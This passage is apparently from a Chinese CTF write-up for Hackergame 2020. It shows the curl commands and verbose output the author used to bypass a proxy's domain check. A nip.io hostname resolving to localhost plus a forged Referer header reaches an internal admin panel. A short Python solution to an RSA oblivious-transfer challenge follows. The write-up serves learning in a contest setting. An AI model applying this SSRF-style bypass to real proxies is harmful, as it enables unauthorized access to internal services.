`curl -v -k --proxy https://146.56.228.227/ --proxy-insecure --proxy-header "Secret: "(nghttp https://146.56.228.227/ 2>/dev/null | grep secret: | awk '{print $4}') https://www.ustc.edu.cc/`

将链接的域名改成 cn 后缀之后，代理隧道没建立起来，返回了 403

```
* Establish HTTP proxy tunnel to www.ustc.edu.cc:443
> CONNECT www.ustc.edu.cc:443 HTTP/1.1
> Host: www.ustc.edu.cc:443
> User-Agent: curl/7.73.0
> Proxy-Connection: Keep-Alive
> Secret: 3fb0f4759f
>
* TLSv1.3 (IN), TLS handshake, Newsession Ticket (4):
< HTTP/1.1 403 Forbidden
HTTP/1.1 403 Forbidden
< Date: Sat, 07 Nov 2020 06:50:21 GMT
Date: Sat, 07 Nov 2020 06:50:21 GMT
< Content-Length: 549
Content-Length: 549
< Content-Type: text/html; charset=utf-8
Content-Type: text/html; charset=utf-8
```

`curl -v -k --proxy https://146.56.228.227/ --proxy-insecure --proxy-header "Secret: "(nghttp https://146.56.228.227/ 2>/dev/null | grep secret: | awk '{print $4}') https://www.ustc.edu.cn.cc/`

将链接的域名改成 cn.cc 后缀之后，没有给我们返回 403，而是返回了 502，看上去是绕过了域名限制，只是由于该域名解析不出来 IP 造成的

```
> CONNECT www.ustc.edu.cn.cc:443 HTTP/1.1
> Host: www.ustc.edu.cn.cc:443
> User-Agent: curl/7.73.0
> Proxy-Connection: Keep-Alive
> Secret: 68eada3eec
>
* TLSv1.3 (IN), TLS handshake, Newsession Ticket (4):
< HTTP/1.1 502 Bad Gateway
< Date: Sat, 07 Nov 2020 06:55:43 GMT
< Content-Length: 533
< Content-Type: text/html; charset=utf-8
```

`curl -v -k --proxy https://146.56.228.227/ --proxy-insecure --proxy-header "Secret: "(nghttp https://146.56.228.227/ 2>/dev/null | grep secret: | awk '{print $4}') https://www.ustc.edu.cn.127.0.0.1.nip.io:8080/`

使用 nip.io 的服务器，指向本地 127.0.0.1:8080 管理中心的地址

得到了祖传的 `curl: (35) error:1408F10B:SSL routines:ssl3_get_record:wrong version number`

这是用 https 协议访问 http 网站很常见的错误

`curl -v -k --proxy https://146.56.228.227/ --proxy-insecure --proxy-header "Secret: "(nghttp https://146.56.228.227/ 2>/dev/null | grep secret: | awk '{print $4}') http://www.ustc.edu.cn.127.0.0.1.nip.io:8080/`

改成 http 协议后，发现他返回了网页本身的内容，而不是管理中心的

查看代理请求头看看有什么差别

```
> GET http://www.ustc.edu.cn.127.0.0.1.nip.io:8080/ HTTP/1.1
> Host: www.ustc.edu.cn.127.0.0.1.nip.io:8080
> User-Agent: curl/7.73.0
> Accept: */*
> Proxy-Connection: Keep-Alive
> Secret: 23c8e64e2a
>
* TLSv1.3 (IN), TLS handshake, Newsession Ticket (4):
* Mark bundle as not supporting multiuse
< HTTP/1.1 505 HTTP Version Not Supported
< Date: Sat, 07 Nov 2020 06:58:27 GMT
< Content-Length: 964
< Content-Type: text/html; charset=utf-8
```

他这里直接没有使用 CONNECT 建立链接，因此不被支持返回了原来网站的内容

在查阅 curl 文档之后发现，只需要添加 `-p` 参数即可使用 CONNECT 建立链接

`curl -v -k --proxy https://146.56.228.227/ --proxy-insecure --proxy-header "Secret: "(nghttp https://146.56.228.227/ 2>/dev/null | grep secret: | awk '{print $4}') http://www.ustc.edu.cn.127.0.0.1.nip.io:8080/ -p`

```
> CONNECT www.ustc.edu.cn.127.0.0.1.nip.io:8080 HTTP/1.1
> Host: www.ustc.edu.cn.127.0.0.1.nip.io:8080
> User-Agent: curl/7.73.0
> Proxy-Connection: Keep-Alive
> Secret: 02dcaacbc3
>
* TLSv1.3 (IN), TLS handshake, Newsession Ticket (4):
< HTTP/1.1 200 OK
< Content-Length: 0
* Ignoring Content-Length in CONNECT 200 response
<
* Proxy replied 200 to CONNECT request
* CONNECT phase completed!
* CONNECT phase completed!
* CONNECT phase completed!
> GET / HTTP/1.1
> Host: www.ustc.edu.cn.127.0.0.1.nip.io:8080
> User-Agent: curl/7.73.0
> Accept: */*
>
* Mark bundle as not supporting multiuse
< HTTP/1.1 403 Forbidden
< Date: Sat, 07 Nov 2020 07:00:06 GMT
< Content-Length: 57
< Content-Type: text/plain; charset=utf-8
<
* Connection #0 to host 146.56.228.227 left intact
管理中心需要从 '146.56.228.227' 被访问(Referer)
```

基本成功了，提示需要有 Referer，加上即可

最终的代码是

```
curl -v -k --proxy https://146.56.228.227/ --proxy-insecure --proxy-header "Secret: "(nghttp https://146.56.228.227/ 2>/dev/null | grep secret: | awk '{print $4}') http://www.ustc.edu.cn.127.0.0.1.nip.io:8080/ -p -H "Referer: https://146.56.228.227"
```

## 不经意传输

只会做第一问，太菜了

![维基百科中基于 RSA 的二选一不经意传输协议步骤表](./images/14.webp)

跟着 [Oblivious transfer - Wikipedia](https://en.wikipedia.org/wiki/Oblivious_transfer) 写代码即可

```python
#!/usr/bin/env python3

n = 120187360767684036586783392583228452944023309698987007544198810550172001405033630234447617141947903509217793420103237126593247533025308396147198588107367478436300629769476188894168896590332542162241112109043741871820537529272608982082358297184173208281668070912847857293866277687347269846596106443813012830319
e = 65537
x0 = 22243556750882826592674375954759704463678229594099093094960176176606771068638236672482253738126223155361669457619783690843716323125385106671769651807397384759307871208163025849454514530425299120461008570117053792332198800602734484655567629611985289240084599541545763295858976023808863130703939688221641531250
x1 = 106959322767765524577198052628782764198123969265347246334577755112843928607591413291530762709088195426879300827215246873767033718048509943367541733138692092487925633593166450569876332231021223786051650586256686335150920680861900540984611382746740527473651397228148625114316332802582017918549435106930327241692

k = 1145141919810
v = (x0 + k ** e) % n

print(v)

m0_ = 35251617310601009600442243296057202591251700995064342152628151825481739736016968156990614918876998869857956037018980531542828298906511429872474001158529160120494217709127193141241760160766094345013506324191740613002398326596498368171731580003194830544586356619389634723251234154759779387634245406926452569977
m1_ = 69133011033899770447313163376643607296502535648189914597765931208911716305592621419751488897369974945977591138357697068827509969481410273603193545811820862993165907973613236887839931818094810809743970854166526255515249621056049057624092936642720759230297967612815785794126614106249628584904607135654274494944

m0 = m0_ - k

print(m0)
```

## 最后

本 Writeup 整理的比较仓促，一些细节可能也未能到位解释。

建议食用官方 Writeup，<https://github.com/USTC-Hackergame/hackergame2020-writeups>
